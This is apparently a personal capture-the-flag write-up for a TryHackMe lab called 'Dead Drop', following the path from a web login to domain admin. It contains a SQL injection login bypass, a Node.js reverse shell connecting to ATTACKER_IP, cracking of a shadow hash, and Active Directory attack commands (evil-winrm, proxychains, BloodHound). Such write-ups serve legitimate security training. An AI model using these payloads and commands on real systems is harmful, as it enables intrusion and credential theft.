Dead_Drop.md


| Machine | Role | Access
|-------- |-------- |------------
| DeadDrop-WEB 	web server | Directly accessible via VPN
| Internal network | Corporate LAN (192.168.11.0/24) | reached through the DMZ

```
In scope:

    All services running on the lab machines
    Any credentials or hashes you discover along the way
    Pivoting from the DMZ into the internal network
    Active Directory enumeration and -based attacks
```

**WebServer ip** = `192.168.11.200`

I put it to **/etc/hosts** as **webserver**

there is no main page, we get redirected to **/login**

we can see a login form here, **SQLi** works:

**admin' OR 1=1--** and abc as pass

we now see **/dashboard**

we can upload files, and it seems like JS is accepted

we will go for some enumeration first

`dirsearch -u http://192.168.11.200/` - /login and /dashboard, both redirect to /login


`dirsearch -u http://192.168.11.200/dashboard/ -H "Cookie: connect.sid=s%3Ah-long-cookie-value"` - did not yield any results (the command works though)

I tried to go for some nikto, did not find anything alarming

`nikto -h http://192.168.11.200/dashboard -Add-header "Cookie: connect.sid=s%3A0_-very-long-cookieEjEw8%2Bxp7A"`

`nmap -sC -sV -p22,80 192.168.11.200`


| PORT   | STATE | SERVICE VERSION
| --- | --- | --- 
 22/tcp | open  | ssh     | OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
 ssh-hostkey: 
   256 dc:16:fc:ac:6d:63:15:0b:77:e2:10:ae:22:88:a8:b4 (ECDSA)
   256 b6:17:97:dd:21:55:24:43:ea:0f:00:5e:48:3a:3b:22 (ED25519)
| PORT   | STATE | SERVICE VERSION
| 80/tcp | open  | http    | Node.js Express framework
 http-title: Did not follow redirect to /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

so I found a node.js revshell on [hacktricks](https://hacktricks.wiki/en/generic-hacking/reverse-shells/linux.html)

```js
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "ATTACKER_IP", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();
```

catch it with `nc -lvnp 8080` and upgrade it with `python3 -c "import pty;pty.spawn('/bin/bash')"`

we are user `node`

quite interesting stuff all around:

right in the web server directory, we find backup

node@tryhackme-2404:/opt/app/backup$ `cat shadow.bak`

```sh
svc-drop:$6$f1331af25300c7f3$7twueSf8eUyvgYnPWElPYpspGgBuYJ.TMGrPZ2OBC6pGq18ZGkkPke9S0tRlQ3EpiRLWEqhgnqkh2BOHfdCCH0:19700:0:99999:7:::
```

so **sha512**. This might not be crackable in reasonable time, but we will try anyway.

save all of this to **hash.txt** and visit friendly man john

`john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

while this runs, more recon:

>node@tryhackme-2404:/home/ubuntu/web-server$ `cat setup.sh`

```sql
INSERT OR IGNORE INTO users (username, password) VALUES ('admin', 'SuperSecretAdm1n!');
  INSERT OR IGNORE INTO users (username, password) VALUES ('svc-backup', 'BackupAgent2024');
\`);
```

interesting aswell... but...

John finished: `dropsofjupiter`   (svc-drop)

thanks john! We use this to ssh

`find / -perm -4000 2>/dev/null` - absolutely nothing

we were supposed to find credentials in some mobile app

found: **deaddrop-mobile.apk**. For some reason, we are unable to serve it to our machine with python and wget, but there is netcat

receiver: `nc -lvnp 8080 > deaddrop.apk`  
sender: `nc -w 3 192.168.21.18 8080 < deaddrop-mobile.apk`

now we can finally ghidra it

the apk had some files nested into it, which I exported

```
AndroidManifest.xml  DebugProbesKt.bin    META-INF
classes2.dex         infrastructure.kdbx  res
classes3.dex         keepass.txt          resources.arsc
classes.dex          kotlin
```

as this was thousands of small files, I ran `tree` on the directory

we fortunately know the username from bash history on the svc-drop machine, so we can grep for it in strings.

`strings *.dex | grep -ir "j.harris"`  
grep: resources.arsc: binary file matches  
grep: classes3.dex: binary file matches

`strings resources.arsc | grep -i drops`  
DropsOfJupiter2026!

oh no, reused passwords...

now we just need to figure out where to log in with it. This is where the room gets tricky

I suppose it is credentials to the domain controller, but we cannot reach it from attacker and from svc-drop, we see it's not on port 22

so my first thought is put something like nmap to svc-drop and try to find the ssh service. It seems somebody already did put some port scanner on here (100% AI slop), so I gave it a try.

who did this? sonnet 4.6 on low?? why did 4 ports take 60 seconds????

```bash
[*] Scanning 192.168.11.100 (ports 1-1024)...

[+] Port 53 is open
[+] Port 88 is open
[+] Port 135 is open
[+] Port 139 is open
KeyboardInterrupt
```

I tried my best to install nmap, but there are so many constraints that I think it's impossible. Nothing worked (THM rooms are often just broken), so I just skipped this part and took a hint.

we do some local port forwarding with

`ssh svc-drop@webserver -L 5985:192.168.11.100:5985`

and now we can run evil-winrm

`evil-winrm -i 127.0.0.1 -u j.harris -p 'DropsOfJupiter2026!'`

we can now run `whoami /all` to discover our privileges

welp, as this is a community-shared room, we already had Administrator and many other privileges,  
so I at least read about what the path should have been  

[good writeup](https://github.com/panhapichkhe/cybersecurity-writeups/blob/main/Dead%20Drop%20-%20THM%20Write-up.md)

### From the writeup

socks proxy  
`ssh -N -D 9050 svc-drop@192.168.11.200`

smb enum (prefaced with proxychains to use the socks proxy)
`proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' --shares`

works, so we can go to bloodhound to collect some AD data

```bash
proxychains bloodhound-python \
-u j.harris \
-p 'DropsOfJupiter2026!' \
-d deaddrop.loc \
-ns 192.168.11.100 \
-dc DEADDROP-DC.deaddrop.loc \
-c All \
--dns-tcp
```

bloodhound time (GUI visualization of AD relationships) - run:

`bloodhound-start` (note: this was a bit problematic for my kali - RAM and stuff)

log in -> import JSON files from current folder -> search j.harris -> Click the J.HARRIS@DEADDROP.LOC node.

now For the permission question, Go to Pathfinding; Set Start Node: J.HARRIS@DEADDROP.LOC and Set End Node: DOMAIN ADMINS@DEADDROP.LOC.

there is a line between the node labeled "AddMember"

this means we can add ourself to the ITSUPPORT-ADMINS group

Because the group is nested within Domain Admins, j.harris instantly inherits Domain Admin privileges.

--the end--
